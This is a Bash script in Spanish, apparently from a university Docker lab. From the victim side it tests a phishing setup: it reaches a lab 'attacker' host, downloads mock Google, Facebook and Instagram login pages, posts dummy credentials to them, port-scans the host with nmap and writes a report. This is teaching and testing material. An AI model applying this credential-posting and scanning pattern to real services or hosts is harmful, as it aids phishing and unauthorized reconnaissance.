#!/bin/bash
# test-phishing.sh
# Script para realizar pruebas controladas desde la máquina víctima

echo "========================================"
echo "    PRUEBAS CONTROLADAS - VÍCTIMA      "
echo "========================================"

# Colores para output
GREEN='\033[0;32m'
BLUE='\033[0;34m'
YELLOW='\033[1;33m'
RED='\033[0;31m'
NC='\033[0m'

# IP del atacante (definida en docker-compose)
ATTACKER_IP="172.30.0.10"
ATTACKER_PORT="80"
RESULTS_DIR="/opt/results"
LOG_FILE="$RESULTS_DIR/test_$(date +%Y%m%d_%H%M%S).log"

# Crear directorio de resultados
mkdir -p $RESULTS_DIR

# Función para loguear resultados
log_result() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] $1" | tee -a $LOG_FILE
}

# Función para test de conectividad
test_connectivity() {
    log_result "=== TEST 1: CONECTIVIDAD CON ATACANTE ==="
    
    echo -e "${BLUE}[*] Probando ping a atacante...${NC}"
    if ping -c 3 $ATTACKER_IP > /dev/null 2>&1; then
        log_result "✅ Ping exitoso a $ATTACKER_IP"
        echo -e "${GREEN}✅ Conectividad OK${NC}"
    else
        log_result "❌ Fallo en ping a $ATTACKER_IP"
        echo -e "${RED}❌ Error de conectividad${NC}"
        return 1
    fi
    
    echo -e "${BLUE}[*] Probando puerto web...${NC}"
    if curl -s --head "http://$ATTACKER_IP:$ATTACKER_PORT" | grep "HTTP" > /dev/null; then
        log_result "✅ Servidor web accesible en $ATTACKER_IP:$ATTACKER_PORT"
        echo -e "${GREEN}✅ Servidor web activo${NC}"
    else
        log_result "❌ Servidor web no accesible"
        echo -e "${RED}❌ Servidor web inaccesible${NC}"
    fi
    
    echo ""
}

# Función para simular ataque phishing básico
simulate_phishing_attempt() {
    local test_name=$1
    local url=$2
    local data=$3
    
    log_result "=== TEST 2: SIMULACIÓN PHISHING - $test_name ==="
    
    echo -e "${YELLOW}[*] Simulando acceso a: $url${NC}"
    log_result "Intentando acceso a: $url"
    
    # Obtener headers
    echo -e "${BLUE}[*] Analizando headers...${NC}"
    curl -I "$url" 2>/dev/null | tee -a $LOG_FILE
    
    # Obtener contenido de la página
    echo -e "${BLUE}[*] Descargando página...${NC}"
    wget -q -O "$RESULTS_DIR/page_$test_name.html" "$url"
    if [ $? -eq 0 ]; then
        log_result "✅ Página descargada: page_$test_name.html"
        echo -e "${GREEN}✅ Página descargada correctamente${NC}"
    fi
    
    # Enviar datos de prueba (si se proporcionan)
    if [ ! -z "$data" ]; then
        echo -e "${YELLOW}[*] Enviando datos de prueba...${NC}"
        echo -e "${RED}⚠️  SIMULACIÓN: Enviando credenciales de prueba${NC}"
        log_result "Enviando datos de prueba: $data"
        
        response=$(curl -s -X POST "$url" -d "$data")
        echo "Respuesta del servidor:"
        echo "$response" | head -20
        log_result "Respuesta recibida: [OK]"
    fi
    
    echo ""
}

# Función para análisis de seguridad
analyze_security() {
    log_result "=== TEST 3: ANÁLISIS DE SEGURIDAD ==="
    
    echo -e "${BLUE}[*] Analizando servidor atacante...${NC}"
    
    # Escaneo básico de puertos
    echo -e "${YELLOW}[*] Escaneando puertos del atacante...${NC}"
    nmap -sS -p 21,22,23,25,53,80,443,8080 $ATTACKER_IP | tee -a $LOG_FILE
    
    # Verificar certificados SSL (si aplica)
    echo -e "${YELLOW}[*] Verificando certificados...${NC}"
    timeout 5 openssl s_client -connect $ATTACKER_IP:443 2>/dev/null | \
        grep -E "subject|issuer|Not" | tee -a $LOG_FILE
    
    # DNS lookup
    echo -e "${YELLOW}[*] Consulta DNS...${NC}"
    dig @$ATTACKER_IP localhost | grep -A5 "ANSWER SECTION" | tee -a $LOG_FILE
    
    echo ""
}

# Función para generar reporte
generate_report() {
    log_result "=== GENERANDO REPORTE FINAL ==="
    
    REPORT_FILE="$RESULTS_DIR/report_$(date +%Y%m%d).md"
    
    cat > $REPORT_FILE << EOF
# Reporte de Pruebas de Phishing - Máquina Víctima

## Información del Test
- **Fecha**: $(date)
- **Atacante**: $ATTACKER_IP
- **Víctima**: $(hostname)
- **Entorno**: Docker Lab Universitario

## Resumen Ejecutivo
Pruebas realizadas con fines educativos para analizar técnicas de phishing.

## Resultados de Tests

### 1. Conectividad
- Ping al atacante: $(grep -c "Ping exitoso" $LOG_FILE || echo "No encontrado")
- Servidor web activo: $(grep -c "Servidor web accesible" $LOG_FILE || echo "No encontrado")

### 2. Simulaciones Realizadas
- Acceso a páginas: $(grep -c "Simulando acceso" $LOG_FILE || echo "0")
- Datos enviados: $(grep -c "Enviando datos" $LOG_FILE || echo "0")

### 3. Hallazgos de Seguridad
Se realizó escaneo de puertos y análisis básico de seguridad.

## Conclusiones Educativas
1. Importancia de verificar URLs antes de introducir datos
2. Valor de herramientas de análisis de red
3. Efectividad de simulaciones controladas para aprendizaje

## Evidencias
- Log completo: $(basename $LOG_FILE)
- Páginas descargadas: $(ls $RESULTS_DIR/*.html 2>/dev/null | wc -l) archivos

---
*Este reporte fue generado automáticamente con fines educativos*
EOF

    echo -e "${GREEN}✅ Reporte generado: $REPORT_FILE${NC}"
    log_result "Reporte generado: $REPORT_FILE"
}

# Menú principal
main_menu() {
    while true; do
        echo ""
        echo -e "${BLUE}=== MENÚ DE PRUEBAS CONTROLADAS ===${NC}"
        echo "1. Test de conectividad básica"
        echo "2. Simulación phishing Google"
        echo "3. Simulación phishing Facebook"
        echo "4. Simulación phishing Instagram"
        echo "5. Análisis de seguridad"
        echo "6. Ejecutar todas las pruebas"
        echo "7. Generar reporte"
        echo "8. Salir"
        echo ""
        
        read -p "Seleccione opción [1-8]: " option
        
        case $option in
            1)
                test_connectivity
                ;;
            2)
                simulate_phishing_attempt "Google" \
                    "http://$ATTACKER_IP:$ATTACKER_PORT" \
                    "username=testuser@edu&password=TestPass123"
                ;;
            3)
                simulate_phishing_attempt "Facebook" \
                    "http://$ATTACKER_IP:$ATTACKER_PORT/login" \
                    "email=test@edu.com&pass=TestPass456"
                ;;
            4)
                simulate_phishing_attempt "Instagram" \
                    "http://$ATTACKER_IP:$ATTACKER_PORT/auth" \
                    "username=test_insta&password=InstaTest789"
                ;;
            5)
                analyze_security
                ;;
            6)
                echo -e "${YELLOW}[*] Ejecutando todas las pruebas...${NC}"
                test_connectivity
                simulate_phishing_attempt "Google" \
                    "http://$ATTACKER_IP:$ATTACKER_PORT" \
                    "username=testuser@edu&password=TestPass123"
                simulate_phishing_attempt "Facebook" \
                    "http://$ATTACKER_IP:$ATTACKER_PORT/login" \
                    "email=test@edu.com&pass=TestPass456"
                analyze_security
                ;;
            7)
                generate_report
                ;;
            8)
                echo -e "${GREEN}[*] Saliendo del sistema de pruebas${NC}"
                exit 0
                ;;
            *)
                echo -e "${RED}[!] Opción no válida${NC}"
                ;;
        esac
        
        read -p "Presione Enter para continuar..."
    done
}

# Mostrar advertencia inicial
echo ""
echo -e "${YELLOW}⚠️  SISTEMA DE PRUEBAS EDUCATIVAS ⚠️${NC}"
echo "Este sistema es para investigación universitaria."
echo "Todas las actividades están siendo monitorizadas."
echo ""

# Iniciar menú principal
main_menu